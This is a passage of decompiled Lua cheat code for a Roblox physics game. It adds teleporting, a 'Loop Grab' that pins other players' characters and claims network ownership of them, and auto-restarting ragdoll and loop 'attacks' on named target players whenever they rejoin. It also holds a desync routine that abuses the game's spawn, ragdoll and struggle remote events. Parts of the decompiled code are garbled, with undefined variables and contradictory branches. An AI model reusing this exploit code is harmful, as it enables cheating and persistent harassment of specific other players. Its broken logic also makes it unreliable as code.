	HumanoidRootPart.CFrame = HumanoidRootPart.CFrame + Humanoid.MoveDirection * t2.value7.TPWalkSpeed.Value / 10
end

Stepped:Connect(t1.value1)

local value82 = {
	Connection = nil,
	TP_KEY = Enum.KeyCode.X,
	MAX_DISTANCE = 3000,
	OFFSET_Y = 3
}

t2.value82 = nil

function t1.value1()
	if t2.value82.Connection then
		t2.value82.Connection:Disconnect()
	end

	t2.value82.Connection = t2.value4.InputBegan:Connect(function(input, gameProcessed)
		if gameProcessed then
			return
		end

		if not (t2.value8.ClickTP and t2.value8.ClickTP.Value) then
			return
		end

		if input.KeyCode ~= t2.value82.TP_KEY then
			return
		end

		local Character = t2.value6.Character

		if Character then
			Character = Character:FindFirstChild("HumanoidRootPart")
		end

		if not Character then
			return
		end

		if t2.value9.Target == nil then
			return
		end

		local Position = Character.Position
		local p = t2.value9.Hit.p

		if not ((p - Position).Magnitude <= t2.value82.MAX_DISTANCE) then
			return
		end

		Character.CFrame = CFrame.new(p + Vector3.new(0, t2.value82.OFFSET_Y, 0))
	end)
end

t2.value82 = value82
t2.value83 = t1.value1

function t2.value84()
	if not t2.value82.Connection then
		return
	end

	t2.value82.Connection:Disconnect()
	t2.value82.Connection = nil
end
function t1.value1(p50)
	local tweenInfo = TweenInfo.new(0.15, Enum.EasingStyle.Sine, Enum.EasingDirection.Out)

	t2.value5:Create(t2.value35.CurrentCamera, tweenInfo, {
		FieldOfView = p50
	}):Play()
end

t2.value85 = {
	Enabled = false,
	NORMAL_FOV = 70,
	INITIAL_ZOOM = 10,
	MIN_ZOOM = 0,
	MAX_ZOOM = 60,
	SCROLL_SPEED = 7,
	IsZooming = false,
	CurrentZoomFov = 10,
	Connections = {
		Began = nil,
		Changed = nil,
		Ended = nil
	}
}
t2.value86 = t1.value1
t2.value87 = nil

function t1.value2()
	t2.value87()
	t2.value85.Connections.Began = t2.value4.InputBegan:Connect(function(input, gameProcessed)
		if gameProcessed then
			return
		end

		if not t2.value85.Enabled then
			return
		end

		if input.KeyCode ~= Enum.KeyCode.Z then
			return
		end

		t2.value85.IsZooming = true
		t2.value85.CurrentZoomFov = t2.value85.INITIAL_ZOOM
		t2.value86(t2.value85.CurrentZoomFov)
	end)
	t2.value85.Connections.Changed = t2.value4.InputChanged:Connect(function(input, gameProcessed)
		local v642 = not gameProcessed

		if v642 then
			if input.UserInputType == Enum.UserInputType.MouseWheel then
				v642 = t2.value85.IsZooming
			else
				v642 = false
			end
		end

		if not v642 then
			return
		end

		local Z = input.Position.Z

		t2.value85.CurrentZoomFov = t2.value85.CurrentZoomFov - Z * t2.value85.SCROLL_SPEED

		local value85 = t2.value85
		local CurrentZoomFov = t2.value85.CurrentZoomFov
		local MIN_ZOOM = t2.value85.MIN_ZOOM
		local MAX_ZOOM = t2.value85.MAX_ZOOM

		value85.CurrentZoomFov = math.clamp(CurrentZoomFov, MIN_ZOOM, MAX_ZOOM)
		t2.value86(t2.value85.CurrentZoomFov)
	end)
	t2.value85.Connections.Ended = t2.value4.InputEnded:Connect(function(input)
		if input.KeyCode ~= Enum.KeyCode.Z then
			return
		end

		t2.value85.IsZooming = false
		t2.value86(t2.value85.NORMAL_FOV)
	end)
end
function t2.value87()
	t2.value85.IsZooming = false
	t2.value86(t2.value85.NORMAL_FOV)

	if t2.value85.Connections.Began then
		t2.value85.Connections.Began:Disconnect()
	end

	if t2.value85.Connections.Changed then
		t2.value85.Connections.Changed:Disconnect()
	end

	if not t2.value85.Connections.Ended then
		return
	end

	t2.value85.Connections.Ended:Disconnect()
end

t2.value88 = t1.value2
t1.value2 = {
	Heartbeat = nil,
	Render = nil,
	Stepped = nil
}
t1.value2 = {
	Enabled = false,
	IsLocking = false,
	LockedTarget = nil,
	HoldDistance = 10,
	MaxRange = 20,
	MinRange = 5,
	Connections = t1.value2,
	InputConnections = {
		Key = nil,
		Wheel = nil
	}
}
t2.value89 = nil

function t1.value1()
	t2.value89.IsLocking = false
	t2.value89.LockedTarget = nil

	if t2.value89.Connections.Heartbeat then
		t2.value89.Connections.Heartbeat:Disconnect()
	end

	if t2.value89.Connections.Render then
		t2.value89.Connections.Render:Disconnect()
	end

	if t2.value89.Connections.Stepped then
		t2.value89.Connections.Stepped:Disconnect()
	end

	if t2.value89.InputConnections.Key then
		t2.value89.InputConnections.Key:Disconnect()
	end

	if not t2.value89.InputConnections.Wheel then
		return
	end

	t2.value89.InputConnections.Wheel:Disconnect()
end

t2.value89 = t1.value2

function t1.value2()
	local Target = t2.value9.Target

	if Target then
		local Model = Target:FindFirstAncestorWhichIsA("Model")

		if Model then
			local playerFromCharacter = t2.value36:GetPlayerFromCharacter(Model)
			local v651

			if playerFromCharacter then
				v651 = playerFromCharacter ~= t2.value6
			else
				v651 = playerFromCharacter
			end

			if v651 then
				local HumanoidRootPart = Model:FindFirstChild("HumanoidRootPart")

				if HumanoidRootPart and (t2.value6.Character.HumanoidRootPart.Position - HumanoidRootPart.Position).Magnitude <= t2.value89.MaxRange then
					return playerFromCharacter
				else
					return nil
				end
			else
				return nil
			end
		else
			return nil
		end
	else
		return nil
	end
end

t2.value90 = t1.value2
t2.value91 = nil

function t1.value2()
	if t2.value89.Connections.Heartbeat then
		t2.value89.Connections.Heartbeat:Disconnect()
	end

	if t2.value89.Connections.Render then
		t2.value89.Connections.Render:Disconnect()
	end

	if t2.value89.Connections.Stepped then
		t2.value89.Connections.Stepped:Disconnect()
	end

	local GrabEvents = t2.value2:FindFirstChild("GrabEvents")
	local SetNetworkOwner_, v655

	if GrabEvents then
		SetNetworkOwner_ = GrabEvents:FindFirstChild("SetNetworkOwner")
		v655 = GrabEvents.FindFirstChild(GrabEvents, "DestroyGrabLine")
	else
		SetNetworkOwner_ = nil
		v655 = nil
	end

	local CurrentCamera = t2.value35.CurrentCamera
	local Character = t2.value89.LockedTarget.Character
	local HumanoidRootPart

	if Character then
		HumanoidRootPart = Character:FindFirstChild("HumanoidRootPart")
	else
		HumanoidRootPart = Character
	end

	if Character then
		Character = Character:FindFirstChild("Humanoid")
	end

	if not (HumanoidRootPart and Character) then
		t2.value89.IsLocking = false

		return
	end

	t2.value89.Connections.Render = t2.value78.RenderStepped:Connect(function()
		if t2.value89.IsLocking and t2.value89.LockedTarget.Character then
			local CFrame_ = CurrentCamera.CFrame
			local v660 = CFrame_.Position + CFrame_.LookVector * t2.value89.HoldDistance
			local cFrame = CFrame.new(v660, CurrentCamera.CFrame.Position)

			t2.value91(HumanoidRootPart, t2.value89.LockedTarget.Character, cFrame)
		end
	end)
	t2.value89.Connections.Stepped = t2.value78.Stepped:Connect(function()
		if not (t2.value89.IsLocking and t2.value89.LockedTarget.Character) then
			return
		end

		if not Character then
			v681 = CurrentCamera.CFrame
			v682 = v681.Position + v681.LookVector * t2.value89.HoldDistance
			v683 = CFrame.new(v682, CurrentCamera.CFrame.Position)
			t2.value91(HumanoidRootPart, t2.value89.LockedTarget.Character, v683)

			return
		end

		Character.PlatformStand = true

		local CFrame_ = CurrentCamera.CFrame
		local v663 = CFrame_.Position + CFrame_.LookVector * t2.value89.HoldDistance
		local cFrame = CFrame.new(v663, CurrentCamera.CFrame.Position)

		t2.value91(HumanoidRootPart, t2.value89.LockedTarget.Character, cFrame)
	end)
	t2.value89.Connections.Heartbeat = t2.value78.Heartbeat:Connect(function()
		if t2.value89.Enabled and (t2.value89.IsLocking and t2.value89.LockedTarget) then
			local Character2 = t2.value89.LockedTarget.Character
			local CFrame_, v667, cFrame

			if Character2 then
			elseif Character2 then
				CFrame_ = CurrentCamera.CFrame
				v667 = CFrame_.Position + CFrame_.LookVector * t2.value89.HoldDistance
				cFrame = CFrame.new(v667, CurrentCamera.CFrame.Position)
				t2.value91(HumanoidRootPart, t2.value89.LockedTarget.Character, cFrame)
				SetNetworkOwner_:FireServer(HumanoidRootPart, HumanoidRootPart.CFrame)

				return
			else
				t2.value89.IsLocking = false
				t2.value89.LockedTarget = nil
				t2.value1:Notify({
					Title = "Loop Grab",
					Description = "Target Lost/Died",
					Time = 1
				})

				return
			end

			Character2 = t2.value89.LockedTarget.Character:FindFirstChild("HumanoidRootPart")

			if Character2 then
				CFrame_ = CurrentCamera.CFrame
				v667 = CFrame_.Position + CFrame_.LookVector * t2.value89.HoldDistance
				cFrame = CFrame.new(v667, CurrentCamera.CFrame.Position)
				t2.value91(HumanoidRootPart, t2.value89.LockedTarget.Character, cFrame)
				SetNetworkOwner_:FireServer(HumanoidRootPart, HumanoidRootPart.CFrame)

				return
			else
				t2.value89.IsLocking = false
				t2.value89.LockedTarget = nil
				t2.value1:Notify({
					Title = "Loop Grab",
					Description = "Target Lost/Died",
					Time = 1
				})

				return
			end
		else
			t2.value89.IsLocking = false

			if t2.value89.Connections.Heartbeat then
				t2.value89.Connections.Heartbeat:Disconnect()
			end

			if t2.value89.Connections.Render then
				t2.value89.Connections.Render:Disconnect()
			end

			if not t2.value89.Connections.Stepped then
				return
			end

			t2.value89.Connections.Stepped:Disconnect()
		end
	end)
end
function t2.value91(p51, p52, p53)
	if p51 then
		p51.CFrame = p53
		p51.AssemblyLinearVelocity = Vector3.zero
		p51.AssemblyAngularVelocity = Vector3.zero

		for _, child in pairs(p52:GetChildren()) do
			if child:IsA("BasePart") then
				child.AssemblyLinearVelocity = Vector3.zero
				child.AssemblyAngularVelocity = Vector3.zero
			end
		end
	end
end

t2.value92 = t1.value2

function t2.value93()
	if t2.value89.InputConnections.Key then
		t2.value89.InputConnections.Key:Disconnect()
	end

	if t2.value89.InputConnections.Wheel then
		t2.value89.InputConnections.Wheel:Disconnect()
	end

	t2.value89.InputConnections.Key = t2.value4.InputBegan:Connect(function(input, gameProcessed)
		if gameProcessed then
			return
		end

		if not t2.value89.Enabled then
			return
		end

		if input.KeyCode ~= Enum.KeyCode.F then
			return
		end

		if t2.value89.IsLocking then
			local LockedTarget = t2.value89.LockedTarget

			if LockedTarget then
				LockedTarget = t2.value89.LockedTarget.Character
			end

			local Humanoid = LockedTarget and t2.value89.LockedTarget.Character:FindFirstChild("Humanoid")

			if Humanoid then
				Humanoid.PlatformStand = false
			end

			t2.value89.IsLocking = false
			t2.value89.LockedTarget = nil

			if t2.value89.Connections.Heartbeat then
				t2.value89.Connections.Heartbeat:Disconnect()
			end

			if t2.value89.Connections.Render then
				t2.value89.Connections.Render:Disconnect()
			end

			if not t2.value89.Connections.Stepped then
				t2.value1:Notify({
					Title = "Loop Grab",
					Description = "Released (Waiting)",
					Time = 1
				})

				return
			end

			t2.value89.Connections.Stepped:Disconnect()
			t2.value1:Notify({
				Title = "Loop Grab",
				Description = "Released (Waiting)",
				Time = 1
			})
		else
			local v673 = t2.value90()

			if v673 then
				t2.value89.LockedTarget = v673
				t2.value89.IsLocking = true
				t2.value92()
				t2.value1:Notify({
					Title = "Loop Grab",
					Description = "LOCKED: " .. v673.DisplayName,
					Time = 2
				})

				return
			end

			local value12 = t2.value1
			local MaxRange = t2.value89.MaxRange

			value12.Notify(value12, {
				Title = "Loop Grab",
				Description = "No Target in Range (" .. MaxRange .. ")",
				Time = 1
			})
		end
	end)
	t2.value89.InputConnections.Wheel = t2.value4.InputChanged:Connect(function(input, _)
		if not (t2.value89.Enabled and t2.value89.IsLocking) then
			return
		end

		if input.UserInputType ~= Enum.UserInputType.MouseWheel then
			return
		end

		if input.Position.Z > 0 then
			local value89 = t2.value89
			local MaxRange = t2.value89.MaxRange
			local v678 = t2.value89.HoldDistance + 2

			value89.HoldDistance = math.min(MaxRange, v678)

			return
		end

		local value89 = t2.value89
		local MinRange = t2.value89.MinRange
		local v684 = t2.value89.HoldDistance - 2

		value89.HoldDistance = math.max(MinRange, v684)
	end)
end

t2.value94 = t1.value1
t2.value6.CharacterAdded:Connect(function(_)
	task.wait(0.5)

	local AntiGrab = t2.value8.AntiGrab

	if AntiGrab then
		AntiGrab = t2.value8.AntiGrab.Value
	end

	if AntiGrab then
		t2.value47()
	end

	local AntiBanana = t2.value8.AntiBanana

	if AntiBanana then
		AntiBanana = t2.value8.AntiBanana.Value
	end

	if AntiBanana then
		task.wait(1)
		StartAntiBanana()
	end

	local AntiLag = t2.value8.AntiLag

	if AntiLag then
		AntiLag = t2.value8.AntiLag.Value
	end

	if AntiLag then
		task.wait(1)
		t2.value33(true)
	end

	if not t2.value81 then
		return
	end

	task.wait(0.2)
	startRagdollWalk()
end)
t1.value1 = t2.value36.PlayerAdded
t1.value1:Connect(function(p54)
	if p54 == t2.value6 then
		return
	end

	local v685, v686, v687 = pairs(t2.value36:GetPlayers())
	local t26 = {}

	while true do
		local v689

		v687, v689 = v685(v686, v687)

		if not v687 then
			break
		end

		if v689 ~= t2.value6 then
			local v690 = "(" .. v689.DisplayName .. ")" .. v689.Name

			table.insert(t26, v690)
		end
	end

	if t2.value7.SpamTarget then
		t2.value7.SpamTarget:SetValues(t26)
	end

	if t2.value7.BlobmanTarget then
		t2.value7.BlobmanTarget:SetValues(t26)
	end

	local TargetName = t2.value55.TargetName

	if TargetName then
		TargetName = p54.Name == t2.value55.TargetName
	end

	if TargetName then
		t2.value55.Target = p54

		local Sound = Instance.new("Sound")

		Sound.SoundId = "rbxassetid://134881862056957"
		Sound.Volume = 1
		Sound.Parent = game:GetService("SoundService")
		Sound:Play()
		Sound.Ended:Once(function()
			Sound:Destroy()
		end)

		local value12 = t2.value1

		value12.Notify(value12, {
			Title = "Target rejoined!..",
			Description = "Spam Target: " .. p54.Name,
			Time = 3
		})
		task.spawn(function()
			p54.CharacterAdded:Wait()
			task.wait()

			local RagdollSpam = t2.value8.RagdollSpam

			if RagdollSpam then
				RagdollSpam = t2.value8.RagdollSpam.Value
			end

			if not RagdollSpam then
				return
			end

			t2.value59()
		end)
	end

	local TargetName2 = t2.value23.TargetName

	if TargetName2 then
		TargetName2 = p54.Name == t2.value23.TargetName
	end

	if not TargetName2 then
		return
	end

	t2.value23.Target = p54

	local value12 = t2.value1

	value12.Notify(value12, {
		Title = "Target rejoined!..",
		Description = "Loop Target: " .. p54.Name,
		Time = 3
	})
	task.spawn(function()
		p54.CharacterAdded:Wait()
		task.wait(1.5)

		local LoopTargetToggle = t2.value8.LoopTargetToggle

		if LoopTargetToggle then
			LoopTargetToggle = t2.value8.LoopTargetToggle.Value
		end

		if not LoopTargetToggle then
			return
		end

		t2.value8.LoopTargetToggle:SetValue(false)
		task.wait(0.2)
		t2.value8.LoopTargetToggle:SetValue(true)
		t2.value1:Notify({
			Title = "Auto Resume",
			Description = "Loop 공격 자동 재시작!",
			Time = 2
		})
	end)
end)
t1.value1 = t2.value36.PlayerRemoving
t1.value1:Connect(function(p55)
	local t27 = {}

	for _, player in pairs(t2.value36:GetPlayers()) do
		local v701

		if player == t2.value6 then
			v701 = false
		else
			v701 = player ~= p55
		end

		if v701 then
			local v702 = "(" .. player.DisplayName .. ")" .. player.Name

			table.insert(t27, v702)
		end
	end

	if t2.value7.SpamTarget then
		t2.value7.SpamTarget:SetValues(t27)
	end

	if t2.value7.BlobmanTarget then
		t2.value7.BlobmanTarget:SetValues(t27)
	end

	if t2.value55.Target == p55 then
		t2.value55.Target = nil
		t2.value1:Notify({
			Title = "Spam SetOwner",
			Description = "Target left..",
			Time = 2
		})
	end

	if t2.value23.Target ~= p55 then
		return
	end

	t2.value23.Target = nil
	t2.value32()
	t2.value1:Notify({
		Title = "Function System",
		Description = "Target left..",
		Time = 2
	})
end)
t1.value1 = t2.value1
t1.value1.ForceCheckbox = false
t1.value2 = game:GetService("Players")

local ReplicatedStorage = game:GetService("ReplicatedStorage")

t1.value3 = game:GetService("RunService")
t2.value95 = t1.value3
t2.value96 = game:GetService("Workspace")
t2.value97 = t1.value2.LocalPlayer
t2.value98 = CFrame.new(158, 261, 331)
t2.value99 = {
	IsAutoMode = false,
	OriginalCFrame = nil,
	IsGucciRunning = false,
	ragdollConnection = nil,
	sitConnection = nil
}
t1.value3 = ReplicatedStorage:WaitForChild("MenuToys"):WaitForChild("SpawnToyRemoteFunction")
t1.value1 = ReplicatedStorage:WaitForChild("CharacterEvents"):WaitForChild("RagdollRemote")
t1.value2 = ReplicatedStorage:WaitForChild("MenuToys"):FindFirstChild("DestroyToy")

local Struggle = ReplicatedStorage:WaitForChild("CharacterEvents"):WaitForChild("Struggle")

t2.value100 = {
	spawn = t1.value3,
	ragdoll = t1.value1,
	destroy = t1.value2,
	struggle = Struggle
}

function t2.value101(_, _) end

t1.value2 = Color3.new()

local value102 = {
	Text = "",
	BackgroundColor3 = t1.value2
}

function t1.value3()
	if t2.value99.ragdollConnection then
		t2.value99.ragdollConnection:Disconnect()
		t2.value99.ragdollConnection = nil
	end

	if not t2.value99.sitConnection then
		return
	end

	t2.value99.sitConnection:Disconnect()
	t2.value99.sitConnection = nil
end

t2.value102 = value102

function t1.value1()
	local v706 = t2.value96:FindFirstChild(t2.value97.Name .. "SpawnedInToys")

	if not v706 then
		return
	end

	local GetChildren = v706.GetChildren

	for _, v in pairs(GetChildren(v706)) do
		if v.Name == "CreatureBlobman" then
			local function v710()
				t2.value100.destroy:FireServer(v)
			end

			pcall(v710)
		end
	end
end

t2.value103 = t1.value3
t2.value104 = t1.value1

function t1.value1()
	local v711 = t2.value96:FindFirstChild(t2.value97.Name .. "SpawnedInToys")

	if v711 then
		return v711.FindFirstChild(v711, "CreatureBlobman")
	else
		return nil
	end
end

t2.value105 = nil

function t1.value2(p56)
	if t2.value99.IsGucciRunning then
		return
	end

	t2.value99.IsGucciRunning = true

	local Character = t2.value97.Character
	local HumanoidRootPart

	if Character then
		HumanoidRootPart = Character:FindFirstChild("HumanoidRootPart")
	else
		HumanoidRootPart = Character
	end

	local Humanoid

	if Character then
		Humanoid = Character:FindFirstChild("Humanoid")
	else
		Humanoid = Character
	end

	if Character then
		if HumanoidRootPart then
			local v715 = Humanoid
		end
	end

	if not v740 then
		t2.value99.IsGucciRunning = false

		return
	end

	local Ragdolled = Humanoid:FindFirstChild("Ragdolled")

	if Ragdolled then
		local v717 = Ragdolled.Value == true
	end

	if v742 then
		t2.value101("RAGDOLLED! WAITING...", Color3.fromRGB(255, 200, 0))
		Humanoid.Sit = false
		Humanoid.AutoRotate = true
		t2.value104()

		while Ragdolled.Value == true do
			task.wait(0.1)
		end
	end

	local v718 = nil
	local tick_ = tick
	local v720 = "GucciDesync_" .. tostring(tick_())

	t2.value95:BindToRenderStep(v720, Enum.RenderPriority.Camera.Value - 1, function()
		local v721 = true

		if v721 then
			v721 = HumanoidRootPart and HumanoidRootPart.Parent

			if v721 then
				v721 = t2.value99.OriginalCFrame
			end
		end

		if not v721 then
			return
		end

		HumanoidRootPart.CFrame = t2.value99.OriginalCFrame
	end)
	task.spawn(function()
		while true do
			local Parent = HumanoidRootPart and HumanoidRootPart.Parent

			if Parent then
				Parent = v718
			end

			if Parent then
				local Head = v718:FindFirstChild("Head")
				local VehicleSeat = v718:FindFirstChild("VehicleSeat") or v718:FindFirstChild("Seat")

				if Head then
					local PartOwner

					if VehicleSeat then
						PartOwner = Head:FindFirstChild("PartOwner")
					else
						PartOwner = VehicleSeat
					end

					if PartOwner then
						HumanoidRootPart.CFrame = VehicleSeat.CFrame + Vector3.new(0, 2, 0)
					else
						HumanoidRootPart.CFrame = Head.CFrame + Vector3.new(0, 3, 0)
					end
				end
			end

			task.wait()
		end
	end)

	local function v726()
		local Head = v718 and v718:FindFirstChild("Head")

		if Head then
			for _, child in pairs(Head:GetChildren()) do
				if child:IsA("WeldConstraint") then
					child:Destroy()
				end
			end
		end

		local function v730()
			t2.value95:UnbindFromRenderStep(v720)
		end

		pcall(v730)

		local OriginalCFrame = p56

		if OriginalCFrame then
			OriginalCFrame = t2.value99.OriginalCFrame
		end

		if not OriginalCFrame then
			t2.value103()
			t2.value99.IsGucciRunning = false

			return
		end

		Character.HumanoidRootPart.CFrame = t2.value99.OriginalCFrame
		t2.value103()
		t2.value99.IsGucciRunning = false
	end

	t2.value101("CLEANING...", Color3.fromRGB(255, 100, 100))

	local u732 = false
	local v733 = t2.value96:FindFirstChild(t2.value97.Name .. "SpawnedInToys")

	local function v734() end

	local CreatureBlobman

	if v733 then
		CreatureBlobman = v733:FindFirstChild("CreatureBlobman")
	else
		CreatureBlobman = v733
	end

	local v736

	if CreatureBlobman then
		local u737 = false

		local function v738(child)
			if child.Name ~= "CreatureBlobman" then
				return
			end

			u737 = true
		end

		local connection = v733.ChildRemoved:Connect(v738)

		t2.value104()

		local now = tick()

		v736 = v718

		local v741 = u737

		while tick() - now < 0.2 and (not v741 and v733:FindFirstChild("CreatureBlobman")) do
			task.wait()
		end

		connection:Disconnect()
	else
		t2.value104()
		v736 = v718
	end

	local Head = nil
	local v743 = false

	for _ = 1, 5 do
		if u732 then
			break
		end

		if v733 then
			local CreatureBlobman2 = v733:FindFirstChild("CreatureBlobman")
		end

		if v769 then
			t2.value104()

			local now = tick()

			while tick() - now < 0.1 and v733:FindFirstChild("CreatureBlobman") do
				task.wait()
			end
		end

		if u732 then
			break
		end

		local u747 = nil
		local connection

		if v733 then
			connection = v733.ChildAdded:Connect(function(child)
				if child.Name ~= "CreatureBlobman" then
					return
				end

				u747 = child
			end)
		else
			connection = nil
		end

		local value98 = t2.value98

		task.spawn(function()
			local function v750()
				t2.value100.spawn:InvokeServer("CreatureBlobman", value98, Vector3.zero)
			end

			pcall(v750)
		end)

		local now = tick()

		while tick() - now < 0.25 and not u732 do
			v718 = u747 or t2.value105()

			if v718 then
				Head = v718:FindFirstChild("Head")

				if Head and v718:FindFirstChild("VehicleSeat") or v718:FindFirstChild("Seat") then
					v736 = v718

					for _, descendant in pairs(v718:GetDescendants()) do
						if descendant:IsA("BasePart") then
							descendant.Anchored = true
						end
					end

					v743 = true

					break
				end
			end

			task.wait()
			v736 = v718
		end

		if connection then
			connection:Disconnect()
		end

		if v743 and v733 then
			local function v754(child)
				local IsGucciRunning

				if child.Name == "CreatureBlobman" then
					IsGucciRunning = t2.value99.IsGucciRunning
				else
					IsGucciRunning = false
				end

				if not IsGucciRunning then
					return
				end

				u732 = true
			end

			v733.ChildRemoved:Connect(v754)
		end

		if v743 then
			break
		end

		t2.value104()
	end

	if u732 or not (v743 and Head) then
		v734()
		v726()

		return
	end

	HumanoidRootPart.CFrame = Head.CFrame + Vector3.new(0, 3, 0)

	if u732 or not (v736 and v736.Parent) then
		v734()
		v726()

		return
	end

	local VehicleSeat = v736:FindFirstChild("VehicleSeat") or v736:FindFirstChild("Seat")

	if not VehicleSeat then
		t2.value101("FAIL: NO SEAT", Color3.fromRGB(255, 50, 50))
		v734()
		v726()

		return
	end

	t2.value101("GUCCI...", Color3.fromRGB(255, 100, 255))

	if t2.value99.ragdollConnection then
		t2.value99.ragdollConnection:Disconnect()
	end

	t2.value99.ragdollConnection = t2.value95.Heartbeat:Connect(function()
		pcall(function()
			t2.value100.ragdoll:FireServer(HumanoidRootPart, 0)
		end)
	end)
	HumanoidRootPart.CFrame = VehicleSeat.CFrame + Vector3.new(0, 2, 0)
	VehicleSeat:Sit(Humanoid)

	if t2.value99.sitConnection then
		t2.value99.sitConnection:Disconnect()
	end

	t2.value99.sitConnection = t2.value95.Heartbeat:Connect(function()
		local Parent = VehicleSeat

		if Parent then
			Parent = VehicleSeat.Parent
		end

		if not Parent then
			return
		end

		VehicleSeat:Sit(Humanoid)
	end)

	local networkPing = t2.value97:GetNetworkPing()
	local math_ = math
	local v760 = networkPing * 2
	local v761 = math_.sqrt(networkPing) * 0.3
	local v762 = v760 * 2.5 + v761 + 0.05
	local v763 = math.clamp(v762, 0, 2)

	task.wait(v763)
	t2.value103()
	v734()

	if u732 or not (v736 and v736.Parent) then
		v726()

		return
	end

	Humanoid.Sit = false
	Humanoid.PlatformStand = true

	if VehicleSeat then
		VehicleSeat.Disabled = true
	end

	if v736 then
		for _, descendant in pairs(v736.GetDescendants(v736)) do
			if descendant:IsA("Weld") or descendant:IsA("Snap") then
				descendant:Destroy()
			end
		end
	end

	HumanoidRootPart.Velocity = Vector3.zero
	Humanoid.PlatformStand = false
	t2.value101("SUCCESS", Color3.fromRGB(50, 255, 100))
	task.delay(0.5, function()
		local Parent = VehicleSeat

		if Parent then
			Parent = VehicleSeat.Parent
		end

		if not Parent then
			return
		end

		local function v767()
			VehicleSeat:Destroy()
		end

		pcall(v767)
	end)
	v726()

	if not t2.value99.IsAutoMode then
		return
	end

	t2.value102.Text = "RUNNING..."
	t2.value102.BackgroundColor3 = Color3.fromRGB(0, 200, 100)
end

t2.value105 = t1.value1
t2.value106 = t1.value2

function t2.value107(p57)
	local Humanoid = p57:WaitForChild("Humanoid", 5)

	if not Humanoid then
		return
	end

	local function v770()
		if not t2.value99.IsAutoMode then
			return
		end

		t2.value104()
		t2.value101("DIED!", Color3.fromRGB(255, 100, 50))
	end

	Humanoid.Died:Connect(v770)
end

if t2.value97.Character then
	t2.value107(t2.value97.Character)
end

t2.value97.CharacterAdded:Connect(function(character)
	t2.value107(character)

	if not t2.value99.IsAutoMode then
		return
	end

	local HumanoidRootPart = character:WaitForChild("HumanoidRootPart", 5)
	local Humanoid

	if HumanoidRootPart then
		Humanoid = character:WaitForChild("Humanoid", 5)
	else
		Humanoid = HumanoidRootPart
	end

	if not Humanoid then
		return
	end

	t2.value99.IsGucciRunning = true
	t2.value103()
	t2.value99.OriginalCFrame = HumanoidRootPart.CFrame
	task.wait()
	t2.value99.IsGucciRunning = false
	task.spawn(function()
		t2.value106(true)
	end)
end)
t2.value108 = task.spawn(function()
	while true do
		task.wait(0.1)

		local IsAutoMode = t2.value99.IsAutoMode

		if IsAutoMode then
			IsAutoMode = not t2.value99.IsGucciRunning
		end

		if not IsAutoMode then
			continue
		end

		local Character = t2.value97.Character
		local Humanoid

		if Character then
			Humanoid = Character:FindFirstChild("Humanoid")
		else
			Humanoid = Character
		end

		local v775

		if Character then
			if Humanoid then
				v775 = Humanoid.Health > 0
			else
				v775 = Humanoid
			end
		else
			v775 = Character
		end

		if not v775 then
			continue
		end

		local v776 = t2.value105()
		local IsHeld = t2.value97:FindFirstChild("IsHeld")
		local Ragdolled = Humanoid:FindFirstChild("Ragdolled")
		local v779

		if Ragdolled then
			v779 = Ragdolled.Value == true
		else
			v779 = Ragdolled
		end

		if v779 then
			t2.value101("RAGDOLLED! CLEANING...", Color3.fromRGB(255, 200, 0))
			Humanoid.Sit = false
			Humanoid.AutoRotate = true
			t2.value104()

			while Ragdolled.Value == true do
				task.wait(0.1)
			end

			local HumanoidRootPart = Character:FindFirstChild("HumanoidRootPart")

			if HumanoidRootPart then
				t2.value99.OriginalCFrame = HumanoidRootPart.CFrame
			end

			t2.value99.IsGucciRunning = false
			t2.value103()
			task.spawn(function()
				t2.value106(true)
			end)

			continue
		else
			local v781

			if IsHeld then
				v781 = IsHeld.Value == true
			else
				v781 = IsHeld
			end

			if v781 then
				t2.value101("HIJACKED! ESCAPING...", Color3.fromRGB(255, 100, 50))
				t2.value104()

				while true do
					local IsAutoMode2

					if IsHeld.Value == true then
						IsAutoMode2 = t2.value99.IsAutoMode
					else
						IsAutoMode2 = false
					end

					if not IsAutoMode2 then
						break
					end

					t2.value100.struggle:FireServer(t2.value97)
					t2.value95.Heartbeat:Wait()

					continue
				end

				Humanoid.Sit = true
				task.wait(0.1)
				Humanoid.Sit = false
				t2.value101("STABILIZING...", Color3.fromRGB(255, 200, 0))
				task.wait(0.3)

				local Ragdolled2 = Humanoid:FindFirstChild("Ragdolled")
				local v784

				if Ragdolled2 then
					v784 = Ragdolled2.Value == true
				else
					v784 = Ragdolled2
				end

				if v784 then
					while Ragdolled2.Value == true do
						task.wait(0.1)
					end
				end

				local HumanoidRootPart = Character:FindFirstChild("HumanoidRootPart")

				if HumanoidRootPart then
					t2.value99.OriginalCFrame = HumanoidRootPart.CFrame
				end

				t2.value99.IsGucciRunning = false
				t2.value103()
				task.spawn(function()
					t2.value106(true)
				end)

				continue
			elseif v776 then
				if Humanoid.Sit ~= true then
					continue
				end

				t2.value101("SIT DETECTED! WAITING...", Color3.fromRGB(255, 150, 0))
				t2.value103()

				while true do
					local IsAutoMode2

					if Humanoid.Sit == true then
						IsAutoMode2 = t2.value99.IsAutoMode
					else
						IsAutoMode2 = false
					end

					if not IsAutoMode2 then
						break
					end

					task.wait()

					continue
				end

				local HumanoidRootPart = Character:FindFirstChild("HumanoidRootPart")

				if HumanoidRootPart then
					t2.value99.OriginalCFrame = HumanoidRootPart.CFrame
				end

				t2.value99.IsGucciRunning = false
				task.spawn(function()
					t2.value106(true)
				end)

				continue
			else
				t2.value103()
				Humanoid.Sit = true
				task.wait(0.1)
				Humanoid.Sit = false
				task.wait(0.05)

				local HumanoidRootPart = Character:FindFirstChild("HumanoidRootPart")

				if HumanoidRootPart then
					t2.value99.OriginalCFrame = HumanoidRootPart.CFrame
				end

				t2.value99.IsGucciRunning = false
				task.spawn(function()
					t2.value106(true)
				end)

				continue
			end
		end
	end
end)

function _G.ToggleGucciV12(p58)
	t2.value99.IsAutoMode = p58

	if t2.value99.IsAutoMode then
		local Character = t2.value97.Character

		if not Character then
			t2.value106(true)

			return
		end

		t2.value99.OriginalCFrame = Character.HumanoidRootPart.CFrame
		t2.value106(true)
	else
		t2.value103()
		t2.value99.IsGucciRunning = false

		local Character = t2.value97.Character

		if Character then
			Character = Character:FindFirstChild("Humanoid")
		end

		if not Character then
			return
		end

		Character.Sit = true
		task.wait(0.1)
		Character.Sit = false
		task.wait(0.5)
	end
end
function _G.UnloadGucciV12()
	t2.value99.IsAutoMode = false
	t2.value103()

	if not t2.value108 then
		return
	end

	task.cancel(t2.value108)
end

t1.value1 = t2.value1

local uDim2 = UDim2.fromOffset(30, 30)

t1.value3 = UDim2.fromOffset(960, 750)

local uDim22 = UDim2.fromScale

